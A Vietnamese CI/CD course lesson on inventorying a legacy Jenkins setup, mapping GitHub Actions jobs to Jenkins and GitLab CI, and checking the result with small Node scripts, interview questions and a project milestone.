<div class="lz-stack"><div class="lz-layer"><span class="lz-k">Cấu hình trong XML</span><span class="lz-v">Thứ bạn đọc ra bằng kiem-ke.mjs: nhãn, executor, chế độ chạy chồng.</span></div><div class="lz-layer"><span class="lz-k">Hàng đợi lúc có tải</span><span class="lz-v">Thứ mô phỏng cho thấy: ai chờ bao lâu, ai kẹt, ai chạy ở sai máy.</span></div><div class="lz-layer"><span class="lz-k">Hậu quả với dự án</span><span class="lz-v">Bản deploy chậm, bí mật lộ trên controller, hai bản deploy giẫm nhau.</span></div></div>
<div class="callout warn"><p><strong>Mô phỏng ≠ thật.</strong> Chương trình giữ đúng ba quy tắc của <a href="https://www.jenkins.io/doc/book/glossary/" target="_blank" rel="noopener">bảng thuật ngữ Jenkins</a>: mỗi executor chạy một việc, nhãn chọn node, việc thừa nằm hàng đợi. Nó bỏ qua: Jenkins thật ưu tiên node từng build job này, thời gian nối agent, kiểu build chạy ngầm, quyền hạn, thứ tự ưu tiên trong hàng đợi. Kết quả chỉ để thấy <em>hình dạng</em> vấn đề, không phải số đo của Jenkins thật.</p></div>

<h3>Chuyển một job: labflow-build sang Jenkinsfile</h3>
<p>Yêu cầu 7 là việc tự tay của bạn, theo đúng cách bài <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-4-freestyle-vs-pipeline">1.4</a> đã chỉ: mỗi thẻ cấu hình của job freestyle trở thành một chỉ thị trong Jenkinsfile. Mở <code>kho-cu/jobs/labflow-build/config.xml</code>, ghi ra giấy từng thẻ rồi tìm chỗ của nó trong Jenkinsfile. Lời giải ở cuối bài có bảng đối chiếu; đừng mở trước khi thử.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — chép ô shell nguyên văn.</strong> Ô lệnh của <code>labflow-build</code> có thể chạy được trong Jenkins nhưng shellcheck không để yên. Nó có <code>cd $WORKSPACE</code> không quote (dễ hỏng khi đường dẫn có dấu cách) và không xử lý cd lỗi. Khi tách ô shell thành tệp <code>ci/build.sh</code>, hãy chạy shellcheck trước khi nghĩ việc đã xong.</p></div>

<h3>Góc kẻ xấu: kiểm kê là bước đầu của cả hai phía</h3>
<p>Bản đồ của bạn cũng là bản đồ của kẻ tấn công. Kẻ xấu muốn biết đúng những điều bạn vừa liệt kê: job nào chạy trên controller, job nào mang bí mật, job nào ai sửa được. Chỉ cần quyền sửa một job chạy trên built-in node là có thể gõ lệnh trên máy controller, nơi giữ <code>secrets/</code> mà bài 1.3 đã tả. Cùng loại nguy là sự cố có thật: <strong>CVE-2024-23897</strong> (Jenkins Security Advisory ngày 24/01/2024, SECURITY-3314) cho phép đọc tệp tuỳ ý trên controller qua CLI tích hợp, và có thể dẫn tới thực thi mã từ xa. Chi tiết xem <a href="https://www.jenkins.io/security/advisory/2024-01-24/" target="_blank" rel="noopener">trang advisory chính thức</a>. Bài học chung: giữ ít thứ nhất có thể trên controller, đừng để job build chạy ở đó, và vá theo advisory.</p>

<h3>Nếu… thì sao</h3>
<ul>
<li><strong>Nếu kho có hàng trăm job, nằm cả trong folder?</strong> Chương trình của bạn chỉ đọc cấp đầu của <code>jobs/</code> và không đi vào folder. Kiểm kê thật phải đệ quy (đi vào từng thư mục con) và phải ghi rõ "chưa kiểm folder nào". Đó là thử thách thêm ở dưới.</li>
<li><strong>Nếu tìm ra mật khẩu viết thẳng?</strong> Việc đầu tiên là đổi mật khẩu đó (xoay bí mật), không phải sửa job. Mật khẩu đã nằm trong lịch sử build, bản sao lưu, và có thể cả log. Cách xử lý đầy đủ ở bài <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-3-ro-ri">4.3</a>.</li>
<li><strong>Nếu job bị tắt từ lâu?</strong> Đừng xoá ngay. Lưu <code>config.xml</code> vào Git, ghi ngày và người hỏi ý kiến, đợi một chu kỳ phát hành rồi mới xoá. Xoá nhầm một job cần tới bản sao lưu mới lấy lại được.</li>
<li><strong>Nếu sửa xong, một job lớn bắt đầu chờ lâu?</strong> Đó là cái giá ở tình huống B: dời việc khỏi controller thì agent phải gánh. Thêm executor hoặc thêm agent, đừng bật lại built-in.</li>
</ul>

<h3>cuongthai.com: khi nào một script vẫn đủ</h3>
<p>Với cuongthai.com (một VPS chạy Docker Compose, build ảnh ở máy nhà, deploy bằng <code>deploy-nha.sh</code>) thì "kiểm kê" gọn hơn nhiều: bạn đọc một script và một tệp compose, không có controller, agent, label hay hàng đợi. Hai điều nguy trong bảng của bạn cũng có bản nhỏ ở đó và đã được xử lý: bí mật nằm một nơi duy nhất trên VPS, và vụ hai lượt deploy đua nhau ngày 03/07 và 06/07/2026 đã được sửa bằng cách bỏ deploy-khi-push, chỉ deploy bằng một script chạy tay theo trình tự cố định. Một người, một VPS, một script thì chưa cần Jenkins. Jenkins hoặc GitLab CI bắt đầu đáng giá khi nhiều người cùng đẩy mã, cần nhiều môi trường có duyệt, cần nhật ký ai làm gì, hoặc khách hàng đòi nền CI tự host. Khi đó bài toán kiểm kê này mới xuất hiện, vì job mọc ra nhanh hơn người nhớ chúng.</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li>Intern được giao Jenkins cũ thường bắt đầu bằng quyền chỉ đọc và một bảng tính. Việc đầu là kiểm kê chứ không sửa. Bản kiểm kê ghi lại: job, máy chạy, người sở hữu, lịch, bí mật, mức quan trọng.</li>
<li>Việc hay giao cho intern: "sửa pipeline đỏ", "thêm một stage quét", "port job freestyle sang Jenkinsfile". Kỹ năng ở lab này dùng cho cả ba.</li>
<li>Job freestyle được chuyển dần sang Jenkinsfile nằm trong repo để review như mã, nhóm theo mẫu lặp để dùng chung shared library (thư viện dùng chung) về sau.</li>
<li>Controller được dựng bằng cấu hình dưới dạng mã, ít plugin, cập nhật theo advisory. Build không chạy trên controller. Credentials chia theo folder hoặc theo đội. Runner/agent riêng cho production. Deploy production có người duyệt.</li>
<li>Chuyển job không xoá job cũ ngay: chạy song song bản cũ và bản mới, so kết quả, rồi mới tắt bản cũ và giữ <code>config.xml</code> trong Git.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>Câu 1 (intern/fresher): "Vì sao không nên để job build chạy trên built-in node?"</strong></p>
<ul><li><em>Trả lời mẫu:</em> built-in node chính là máy controller, nơi giữ cấu hình và bí mật của cả hệ thống. Build là mã người khác viết nên chạy ở đó là cho mã đó cùng máy với bí mật. Đặt executor của built-in về 0 và build trên agent.</li><li><em>Đào sâu:</em> "Nếu đã về 0 mà job freestyle không đòi nhãn thì sao?" Nó nằm hàng đợi vì không có máy nào hợp lệ, hoặc rơi vào agent bất kỳ nếu có.</li><li><em>Lỗi hay gặp:</em> nói "vì controller yếu". Lý do chính là bảo mật, không phải sức mạnh.</li></ul>
<p><strong>Câu 2 (intern/fresher): "Em nhận một Jenkins cũ toàn job freestyle, em làm gì đầu tiên?"</strong></p>
<ul><li><em>Trả lời mẫu:</em> xin quyền đọc, sao chép cấu hình ra nơi an toàn, kiểm kê (job, máy chạy, lịch, bí mật, ai dùng), xếp thứ tự rủi ro, chưa sửa gì. Sau đó chuyển từng job nhỏ, chạy song song cũ và mới.</li><li><em>Đào sâu:</em> "Vì sao chưa sửa ngay?" Vì chưa biết cái gì đang phụ thuộc vào nó; job tưởng bỏ đi có thể là khâu cuối của một quy trình hằng tuần.</li><li><em>Lỗi hay gặp:</em> nhảy vào viết lại tất cả bằng Jenkinsfile mà chưa có bản đồ.</li></ul>
<p><strong>Câu 3 (1–2 năm): "Một job nằm hàng đợi hàng giờ không chạy, em chẩn đoán thế nào?"</strong></p>
<ul><li><em>Trả lời mẫu:</em> đọc lý do chờ trong hàng đợi, kiểm nhãn job đòi có node nào mang không, node đó online không, còn executor trống không, mode có phải <code>EXCLUSIVE</code> không, job có đang bị khoá chạy chồng bởi lượt trước không.</li><li><em>Đào sâu:</em> "Nhãn đúng, máy online, vẫn chờ?" Hết executor, hoặc executor đang bị một build giữ mà không làm gì (bài 1.2).</li><li><em>Lỗi hay gặp:</em> khởi động lại Jenkins trước khi đọc lý do chờ.</li></ul>
<p><strong>Câu 4 (3+ năm): "Công ty có vài trăm job freestyle. Em đề xuất lộ trình chuyển sang pipeline as code thế nào?"</strong></p>
<ul><li><em>Trả lời mẫu:</em> kiểm kê bằng script, nhóm job theo mẫu lặp (cùng loại build), viết một Jenkinsfile mẫu hay shared library cho mỗi nhóm, chuyển theo đợt nhỏ bắt đầu từ job ít rủi ro, chạy song song cũ-mới và so kết quả, ghi chuẩn "xong" cho từng job, cuối cùng tắt rồi mới xoá job cũ.</li><li><em>Đào sâu:</em> "Đo thành công bằng gì?" Số job còn lại, thời gian build, số lần pipeline đỏ vì cấu hình, số bí mật viết thẳng còn sót.</li><li><em>Lỗi hay gặp:</em> hứa chuyển hết trong một sprint, không có kế hoạch quay lui.</li></ul>
<p>Có thể tập thêm câu hỏi CI/CD chung ở <a href="/courses/interview-prep/learn?lessonSlug=pv-5-3-cicd">bài 5.3 của khoá interview-prep</a>.</p>

<h3>🛠 Mốc dự án 1: bản đồ job hiện có của đề tài bạn</h3>
<p>Mốc này áp vào đề tài bạn đã đăng ký ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-8-bat-dau-tai-day">bài 0.8</a>. Tên mốc là "bản đồ job hiện có": trước khi viết Jenkinsfile hay <code>.gitlab-ci.yml</code> cho đề tài, bạn phải biết nó hiện đang chạy những việc gì, ở đâu, cần bí mật nào, và mỗi việc sẽ thành gì ở hai nền còn lại. Chương 9 sẽ dùng chính pipeline LabFlow của khoá github-actions (<a href="/courses/github-actions/learn?lessonSlug=ga-15-1-ci-cho-pr">15.1</a>, <a href="/courses/github-actions/learn?lessonSlug=ga-15-2-build-anh">15.2</a>, <a href="/courses/github-actions/learn?lessonSlug=ga-15-3-deploy-an-toan">15.3</a>) làm bản gốc để port; bản đồ hôm nay là bước chuẩn bị.</p>
<h4>✅ Yêu cầu bắt buộc</h4>
<ol>
<li>Liệt kê mọi "job" đề tài của bạn đang có. Nếu có workflow GitHub Actions thì mỗi job của workflow là một dòng. Nếu chưa có CI thì mỗi lệnh bạn gõ tay trước khi nộp bài (lint, test, build) là một dòng.</li>
<li>Mỗi dòng có đủ sáu ô: job, chạy ở đâu, cần gì (công cụ, bí mật, dịch vụ), sang Jenkins thành gì, sang GitLab CI thành gì, rủi ro.</li>
<li>Ghi vào <code>docs/ban-do-job.md</code> trong repo đề tài, dưới dạng bảng Markdown.</li>
<li>Chạy bộ kiểm của bài và dán kết quả vào README mục "Mốc 1".</li>
</ol>
<h4>⭐ Nâng cao (tuỳ chọn)</h4>
<ul><li>Với mỗi bí mật, ghi nó đang nằm ở đâu hôm nay và nên nằm ở đâu ở Jenkins và GitLab CI.</li></ul>
<h4>🧭 Mốc này nghĩa là gì với từng đề tài</h4>
<table><thead><tr><th>Đề tài</th><th>"Job hiện có" của bạn là</th></tr></thead><tbody>
<tr><td>LabFlow API (Express + TypeScript + Prisma + PostgreSQL)</td><td>Test, smoke test, build ảnh Docker; lệnh Prisma migrate là một dòng riêng cần chú ý</td></tr>
<tr><td>API đồ án SDN302 của bạn</td><td>Thường chưa có CI: mỗi lệnh bạn gõ tay trước khi nộp (lint, test, chạy thử) là một dòng</td></tr>
<tr><td>Dịch vụ Spring Boot build bằng Maven hoặc Gradle</td><td>Test, đóng gói jar, build ảnh; agent cần JDK, ghi rõ phiên bản</td></tr>
<tr><td>Web Next.js có test và ảnh Docker</td><td>Lint, typecheck, test, build, ảnh Docker; ghi biến môi trường lúc build</td></tr>
<tr><td>Ứng dụng React Native của MMA301</td><td>Lint, typecheck, test (không bắt buộc build bản cài đặt)</td></tr>
<tr><td>Đề tài tự chọn</td><td>Mọi lệnh bạn chạy trước khi tin rằng bản này dùng được</td></tr>
</tbody></table>
<h4>▶️ Ví dụ chạy được: repo-mau</h4>
<p>Để thấy các bước đi, bài dùng một repo mẫu nhỏ (không phải đề tài nào trong danh sách, và không phải pipeline gốc ở chương 9). Lưu workflow này thành <code>lab15/repo-mau/.github/workflows/ci.yml</code>:</p>
<pre><code class="language-yaml">name: labflow-ci
on:
  pull_request:
  push:
    branches: [main]
permissions:
  contents: read
concurrency:
  group: labflow-&#36;{{ github.ref }}
  cancel-in-progress: true
jobs:
  test:
    runs-on: ubuntu-24.04
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 22
          cache: npm
      - run: npm ci
      - run: npm test
  image:
    needs: test
    runs-on: ubuntu-24.04
    permissions:
      contents: read
      packages: write
    steps:
      - uses: actions/checkout@v4
      - uses: docker/login-action@v3
        with:
          registry: ghcr.io
          username: &#36;{{ github.actor }}
          password: &#36;{{ secrets.GITHUB_TOKEN }}
      - uses: docker/build-push-action@v6
        with:
          context: .
          push: true
          tags: ghcr.io/example/labflow:&#36;{{ github.sha }}
  deploy:
    needs: image
    if: github.ref == 'refs/heads/main'
    runs-on: ubuntu-24.04
    environment: production
    concurrency: deploy-production
    steps:
      - uses: actions/checkout@v4
      - run: ./ci/deploy.sh
        env:
          DEPLOY_SSH_KEY: &#36;{{ secrets.DEPLOY_SSH_KEY }}
      - uses: actions/upload-artifact@v4
        with:
          name: deploy-log
          path: deploy.log</code></pre>
<p>Workflow này đã được <code>actionlint</code> 1.7.12 (công cụ soát workflow GitHub Actions) chạy thật trên máy soạn. Không có lỗi nào, mã thoát 0:</p>
<div class="out">mã thoát: 0</div>
<p>Lưu chương trình sinh bản đồ thành <code>lab15/06-ban-do.mjs</code>. Nó đọc workflow bằng js-yaml (thư viện đọc YAML) và in gợi ý chuyển cho từng job:</p>
<pre><code class="language-javascript">// Dùng: node 06-ban-do.mjs repo-mau/.github/workflows/ci.yml
// Đọc một workflow GitHub Actions và in BẢN ĐỒ JOB: mỗi job sẽ thành gì ở Jenkins và GitLab CI.
// Đây là bảng gợi ý theo quy tắc tự đặt của bài, KHÔNG phải bộ chuyển đổi tự động.
import fs from 'node:fs';
import yaml from 'js-yaml';

const wf = yaml.load(fs.readFileSync(process.argv[2], 'utf8'));
console.log('MÔ PHỎNG (không phải công cụ chuyển đổi thật) — bảng gợi ý theo quy tắc tự đặt của bài, đọc bằng js-yaml');
console.log(&#96;workflow: &#36;{wf.name} | khoá cấp cao: &#36;{Object.keys(wf).join(', ')}&#96;);

// action -&gt; hướng thay ở hai nền (chỉ những cái bài này chắc chắn; cái lạ in "chưa có trong bảng")
const THAY = [
  [/^actions&#92;/checkout@/, 'Jenkins: declarative tự checkout khi Jenkinsfile lấy từ SCM (tắt bằng skipDefaultCheckout) | GitLab: runner tự clone'],
  [/^actions&#92;/setup-node@/, 'Jenkins: cài Node trên agent hoặc dùng agent Docker | GitLab: image: node:22'],
  [/^docker&#92;//, 'viết thành lệnh docker login / build / push trong script'],
  [/^actions&#92;/upload-artifact@/, 'Jenkins: archiveArtifacts | GitLab: artifacts:'],
];
const huong = (u) =&gt; (THAY.find(([re]) =&gt; re.test(u)) ?? [null, 'chưa có trong bảng — phải tự tìm'])[1];
const bi = (s) =&gt; [...new Set([...JSON.stringify(s).matchAll(/secrets&#92;.([A-Z0-9_]+)/g)].map((m) =&gt; m[1]))];
for (const [ten, job] of Object.entries(wf.jobs)) {
  const dung = (job.steps ?? []).filter((s) =&gt; s.uses).map((s) =&gt; s.uses);
  const lenh = (job.steps ?? []).filter((s) =&gt; s.run).map((s) =&gt; s.run);
  const kho = bi(job).filter((k) =&gt; k !== 'GITHUB_TOKEN');
  const coTokenTuCap = JSON.stringify(job).includes('secrets.GITHUB_TOKEN');
  console.log(&#96;&#92;n[&#36;{ten}]&#96;);
  console.log(&#96;  chạy trên     : runs-on &#36;{job['runs-on']}  =&gt;  Jenkins: agent { label '...' } (nhãn bạn đặt) | GitLab: tags của runner&#96;);
  console.log(&#96;  chạy sau      : &#36;{job.needs ? 'needs ' + [].concat(job.needs).join(',') + '  =&gt;  Jenkins: stage đứng sau | GitLab: needs:' : '(đầu chuỗi)'}&#96;);
  console.log(&#96;  lệnh run      : &#36;{lenh.length} bước  =&gt;  giữ nguyên trong script của kho mã&#96;);
  console.log(&#96;  action (uses) : &#36;{dung.length ? '' : '-'}&#96;);
  for (const u of dung) console.log(&#96;      &#36;{u.padEnd(30)} =&gt;  &#36;{huong(u)}&#96;);
  console.log(&#96;  bí mật        : &#36;{kho.length ? kho.join(', ') + '  =&gt;  tạo credentials (Jenkins) / biến CI (GitLab)' : '-'}&#96;);
  if (coTokenTuCap) console.log('  lưu ý         : secrets.GITHUB_TOKEN do GitHub tự cấp — Jenkins/GitLab không có, phải tạo token thay');
  console.log(&#96;  điều kiện     : &#36;{job.if ?? '-'}&#96;);
  console.log(&#96;  environment   : &#36;{job.environment ?? '-'}&#36;{job.environment ? '  =&gt;  cổng duyệt: Jenkins input | GitLab protected environment' : ''}&#96;);
  console.log(&#96;  chống chạy chồng: &#36;{job.concurrency ? JSON.stringify(job.concurrency) + '  =&gt;  Jenkins disableConcurrentBuilds | GitLab resource_group' : '-'}&#96;);
}</code></pre>
<p>Chạy <code>node 06-ban-do.mjs repo-mau/.github/workflows/ci.yml</code>. Output thật:</p>
<div class="out">MÔ PHỎNG (không phải công cụ chuyển đổi thật) — bảng gợi ý theo quy tắc tự đặt của bài, đọc bằng js-yaml
workflow: labflow-ci | khoá cấp cao: name, on, permissions, concurrency, jobs

[test]
  chạy trên     : runs-on ubuntu-24.04  =&gt;  Jenkins: agent { label '...' } (nhãn bạn đặt) | GitLab: tags của runner
  chạy sau      : (đầu chuỗi)
  lệnh run      : 2 bước  =&gt;  giữ nguyên trong script của kho mã
  action (uses) : 
      actions/checkout@v4            =&gt;  Jenkins: declarative tự checkout khi Jenkinsfile lấy từ SCM (tắt bằng skipDefaultCheckout) | GitLab: runner tự clone
      actions/setup-node@v4          =&gt;  Jenkins: cài Node trên agent hoặc dùng agent Docker | GitLab: image: node:22
  bí mật        : -
  điều kiện     : -
  environment   : -
  chống chạy chồng: -

[image]
  chạy trên     : runs-on ubuntu-24.04  =&gt;  Jenkins: agent { label '...' } (nhãn bạn đặt) | GitLab: tags của runner
  chạy sau      : needs test  =&gt;  Jenkins: stage đứng sau | GitLab: needs:
  lệnh run      : 0 bước  =&gt;  giữ nguyên trong script của kho mã
  action (uses) : 
      actions/checkout@v4            =&gt;  Jenkins: declarative tự checkout khi Jenkinsfile lấy từ SCM (tắt bằng skipDefaultCheckout) | GitLab: runner tự clone
      docker/login-action@v3         =&gt;  viết thành lệnh docker login / build / push trong script
      docker/build-push-action@v6    =&gt;  viết thành lệnh docker login / build / push trong script
  bí mật        : -
  lưu ý         : secrets.GITHUB_TOKEN do GitHub tự cấp — Jenkins/GitLab không có, phải tạo token thay
  điều kiện     : -
  environment   : -
  chống chạy chồng: -

[deploy]
  chạy trên     : runs-on ubuntu-24.04  =&gt;  Jenkins: agent { label '...' } (nhãn bạn đặt) | GitLab: tags của runner
  chạy sau      : needs image  =&gt;  Jenkins: stage đứng sau | GitLab: needs:
  lệnh run      : 1 bước  =&gt;  giữ nguyên trong script của kho mã
  action (uses) : 
      actions/checkout@v4            =&gt;  Jenkins: declarative tự checkout khi Jenkinsfile lấy từ SCM (tắt bằng skipDefaultCheckout) | GitLab: runner tự clone
      actions/upload-artifact@v4     =&gt;  Jenkins: archiveArtifacts | GitLab: artifacts:
  bí mật        : DEPLOY_SSH_KEY  =&gt;  tạo credentials (Jenkins) / biến CI (GitLab)
  điều kiện     : github.ref == 'refs/heads/main'
  environment   : production  =&gt;  cổng duyệt: Jenkins input | GitLab protected environment
  chống chạy chồng: "deploy-production"  =&gt;  Jenkins disableConcurrentBuilds | GitLab resource_group</div>
<p>Đây là <strong>mô phỏng</strong>, không phải công cụ chuyển đổi: nó chỉ áp bảng quy tắc nhỏ do bài tự đặt và để các action lạ nằm ngoài bảng. Đừng dùng nó như bản dịch. Nó giúp bạn khỏi quên một job, một bí mật hay một cổng duyệt khi lập bản đồ. Sau khi đọc bảng, viết tay <code>repo-mau/docs/ban-do-job.md</code>:</p>
<pre><code class="language-text"># Bản đồ job: labflow-ci

| Job (GitHub Actions) | Chạy ở đâu | Cần gì | Sang Jenkins | Sang GitLab CI | Rủi ro |
|---|---|---|---|---|---|
| test | ubuntu-24.04 | Node 22, cache npm | stage Test; agent label linux có Node | job test; image node:22; cache | cache khai báo khác |
| image | ubuntu-24.04 | Docker, quyền ghi registry | stage Image; credentials của registry | job image; registry của GitLab | GITHUB_TOKEN không có ở nền khác |
| deploy | ubuntu-24.04 | environment production, DEPLOY_SSH_KEY | stage Deploy sau bước input; credentials | environment production, when manual, resource_group | hai lượt deploy chạy chồng |</code></pre>
<p>Cuối cùng, bộ kiểm của mốc: mỗi job của workflow phải có một dòng đủ sáu ô, không ô nào trống. Lưu thành <code>lab15/07-kiem-moc.mjs</code>:</p>
<pre><code class="language-javascript">// Dùng: node 07-kiem-moc.mjs repo-mau/.github/workflows/ci.yml repo-mau/docs/ban-do-job.md
// Mỗi job của workflow phải có một dòng bảng, đủ 6 ô, không ô nào trống.
import fs from 'node:fs';
import yaml from 'js-yaml';

const wf = yaml.load(fs.readFileSync(process.argv[2], 'utf8'));
const dong = fs.readFileSync(process.argv[3], 'utf8').split('&#92;n').filter((l) =&gt; l.startsWith('|'));
let loi = 0;
for (const ten of Object.keys(wf.jobs)) {
  const o = dong.find((l) =&gt; l.split('|')[1]?.trim() === ten)?.split('|').slice(1, -1).map((x) =&gt; x.trim());
  if (!o) { console.log(&#96;THIẾU  &#36;{ten}: chưa có dòng nào&#96;); loi++; continue; }
  const trong = o.map((x, i) =&gt; (x ? null : i + 1)).filter(Boolean);
  if (o.length !== 6 || trong.length) { console.log(&#96;LỖI    &#36;{ten}: &#36;{o.length} ô, ô trống: &#36;{trong.join(',') || '-'}&#96;); loi++; } else console.log(&#96;ĐỦ     &#36;{ten}&#96;);
}
console.log(loi ? &#96;CHƯA ĐẠT: &#36;{loi} job&#96; : 'ĐẠT: mọi job đã có dòng đủ ô');</code></pre>
<p>Chạy <code>node 07-kiem-moc.mjs repo-mau/.github/workflows/ci.yml repo-mau/docs/ban-do-job.md</code>:</p>
<div class="out">ĐỦ     test
ĐỦ     image
ĐỦ     deploy
ĐẠT: mọi job đã có dòng đủ ô</div>
<p>Và đây là output khi cố tình xoá dòng <code>deploy</code> và để trống một ô của dòng <code>image</code>, để bạn thấy bộ kiểm có bắt được:</p>
<div class="out">ĐỦ     test
LỖI    image: 6 ô, ô trống: 3
THIẾU  deploy: chưa có dòng nào
CHƯA ĐẠT: 2 job</div>
<div class="callout ok"><p><strong>🎯 Đạt khi</strong></p><ul><li>Bộ kiểm in <code>ĐẠT</code> trên workflow và bản đồ của đề tài bạn</li><li>Mỗi bí mật trong workflow có mặt ở cột "Cần gì" hoặc "Rủi ro"</li><li>Bạn giải thích được vì sao mỗi dòng "sang Jenkins" và "sang GitLab CI" là như vậy, hoặc ghi "chưa biết, sẽ học ở bài X.Y" kèm lý do</li></ul></div>
<h4>📤 Nộp bài</h4>
<ul><li>link repo kèm commit hoặc tag của mốc này, trong đó có <code>docs/ban-do-job.md</code></li><li>ảnh chụp hoặc đoạn dán output của bộ kiểm</li></ul>
<p>Dán link vào khung nộp bài dưới bài này, tick các mục "Đạt khi", rồi đánh dấu mốc đã xong.</p>

<h3>Chạy thật trên Jenkins của bạn</h3>
<p>Phần trên chạy bằng Node trên máy bạn. Phần này chạy trên Jenkins dựng ở bài 0.1. Tạo một API token cho người dùng của bạn (Jenkins có hướng dẫn ở <a href="https://www.jenkins.io/doc/book/using/remote-access-api/" target="_blank" rel="noopener">trang Remote Access API</a>), đặt vào biến môi trường rồi gọi:</p>
<pre><code class="language-bash">export JENKINS_USER=ten-cua-ban
export JENKINS_TOKEN=token-vua-tao
curl -gs -u "$JENKINS_USER:$JENKINS_TOKEN" &#92;
  'http://127.0.0.1:8080/computer/api/json?tree=computer[displayName,numExecutors,offline]'
curl -gs -u "$JENKINS_USER:$JENKINS_TOKEN" &#92;
  'http://127.0.0.1:8080/api/json?tree=jobs[name,color]'</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Jenkins) — trên máy bạn, cần thấy:</strong> lệnh đầu trả một chuỗi JSON có mảng <code>computer</code>. Phần tử đầu thường là controller (built-in node, tên hiển thị tuỳ phiên bản) và các agent bạn đã nối ở bài 1.2. Mỗi phần tử có <code>displayName</code>, <code>numExecutors</code> và <code>offline</code>. Lệnh sau trả mảng <code>jobs</code>; nếu bạn chưa tạo job nào thì mảng rỗng. <strong>Đạt khi:</strong> bạn đọc được số executor của built-in node. Nếu nó khác 0, đó chính là phát hiện <code>chay-tren-controller</code> trên Jenkins của bạn.</p></div>
<p>Rồi đưa cấu hình thật của lab qua chương trình kiểm kê của bạn. Chỉ chép ba thứ cần đọc. <strong>Không</strong> chép <code>secrets/</code> và <code>credentials.xml</code>:</p>
<pre><code class="language-bash">mkdir kho-that
docker cp jgc-lab-jenkins-1:/var/jenkins_home/config.xml kho-that/config.xml
docker cp jgc-lab-jenkins-1:/var/jenkins_home/nodes kho-that/nodes
docker cp jgc-lab-jenkins-1:/var/jenkins_home/jobs kho-that/jobs
node kiem-ke.mjs kho-that</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không dùng Docker) — trên máy bạn, cần thấy:</strong> một bảng giống bảng của <code>kho-cu</code> nhưng với các job và agent thật của lab. Tên container có thể khác <code>jgc-lab-jenkins-1</code>: kiểm bằng <code>docker ps</code>. Nếu <code>jobs</code> chưa tồn tại, <code>docker cp</code> báo lỗi: tạo một job trước (ví dụ job Pipeline <code>lab15-build</code> ở phần lời giải). Job kiểu Pipeline không có <code>assignedNode</code> trong XML, nên bảng ghi <code>trong-script</code> cho chúng. <strong>Đạt khi:</strong> chương trình chạy không lỗi và mỗi job thật của bạn có một dòng.</p></div>

<h3>🚀 Thử thách thêm</h3>
<ul>
<li><strong>Luật thứ bảy: lịch không rải.</strong> Cú pháp lịch của Jenkins có chữ <code>H</code> (viết tắt của hash, một cách chọn phút tự động theo tên job) để các job không cùng nổ vào một phút. Viết luật <code>lich-khong-rai</code> bắt job có lịch mà không dùng <code>H</code>. Trên <code>kho-cu</code> kết quả đúng chỉ là <code>labflow-old-report</code> (lịch <code>0 6 * * 1</code>).</li>
<li><strong>Đi vào folder.</strong> Sửa <code>doc-kho.mjs</code> để đệ quy vào thư mục con <code>jobs/</code> của folder. Cẩn thận: folder thật có <code>config.xml</code> riêng và job con nằm trong <code>jobs/ten-folder/jobs/</code>.</li>
<li><strong>Port job deploy.</strong> Viết Jenkinsfile cho <code>labflow-deploy-staging</code>, lấy <code>staging-token</code> từ credentials thay vì biến môi trường tự do. Cách đúng học ở bài <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-2-credentials">4.2</a>; hãy thử viết nháp trước rồi so.</li>
</ul>

<h3>✅ Lời giải tham khảo (làm xong mới đọc)</h3>
<h4>Sáu luật</h4>
<p>Thay khối <code>LUAT</code> trong <code>kiem-ke.mjs</code> bằng đoạn sau. Phần còn lại của tệp giữ nguyên.</p>
<pre><code class="language-javascript">// Mỗi luật nhận một job và trả về true nếu job vi phạm.
const LUAT = {
  'da-tat': (j) =&gt; j.tat,
  // Job không đòi nhãn, built-in còn executor ⇒ có thể rơi vào controller.
  'chay-tren-controller': (j) =&gt; j.loai === 'project' &amp;&amp; j.canRoam &amp;&amp; kho.builtIn.executors &gt; 0 &amp;&amp; kho.builtIn.mode === 'NORMAL',
  // Có đòi nhãn nhưng không node nào thoả ⇒ nằm hàng đợi mãi.
  'nhan-mo-coi': (j) =&gt; j.loai === 'project' &amp;&amp; !j.canRoam &amp;&amp; !kho.nodes.some((n) =&gt; khopNhan(j.nhan, n.labels)),
  // Tên biến nghe như bí mật, gán một giá trị viết thẳng (không bắt đầu bằng $).
  'bi-mat-thang': (j) =&gt; /(PASSWORD|PASSWD|SECRET|TOKEN|API_?KEY)&#92;w*&#92;s*=&#92;s*["']?[^$"'&#92;s]/i.test(j.lenh),
  'khong-gioi-han-lich-su': (j) =&gt; j.giuBuild === null,
  'chay-chong-deploy': (j) =&gt; j.chayChong &amp;&amp; /deploy/.test(j.ten),
};</code></pre>
<p>Chạy lại <code>node kiem-ke.mjs kho-cu</code>. Output thật của lời giải:</p>
<div class="out">built-in: 2 executor | node: agent-arm(1; arm64) agent-linux-1(2; linux,docker) agent-linux-2(1; linux)
job                     nơi chạy              lịch          giữ build  phát hiện
labflow-build           label:linux           H/5 * * * *   10         -
labflow-deploy-prod     label:linux           -             -          bi-mat-thang,khong-gioi-han-lich-su,chay-chong-deploy
labflow-deploy-staging  bat-ky                -             20         chay-tren-controller
labflow-nightly-image   label:linux &amp;&amp; docker H 2 * * *     -          khong-gioi-han-lich-su
labflow-old-report      label:linux           0 6 * * 1     -          da-tat,khong-gioi-han-lich-su
labflow-win-installer   label:windows         -             5          nhan-mo-coi</div>
<p>Bốn điểm hay bị sai:</p>
<ul>
<li><code>labflow-deploy-staging</code> <strong>không</strong> bị <code>bi-mat-thang</code>. Nó dùng credentials, lệnh chỉ có <code>$STAGING_TOKEN</code>, không có phép gán.</li>
<li><code>labflow-build</code> sạch cả sáu luật. Nó là job mẫu "đủ tốt", cũng là job bạn chuyển đầu tiên.</li>
<li><code>labflow-old-report</code> bị cả <code>da-tat</code> lẫn <code>khong-gioi-han-lich-su</code>. Hai điều khác nhau: một job tắt vẫn để lại lịch sử cũ trên đĩa.</li>
<li><code>labflow-deploy-prod</code> bị ba luật. Đây là job bạn đưa lên đầu danh sách sửa.</li>
</ul>
<h4>Jenkinsfile.build và ci/build.sh</h4>
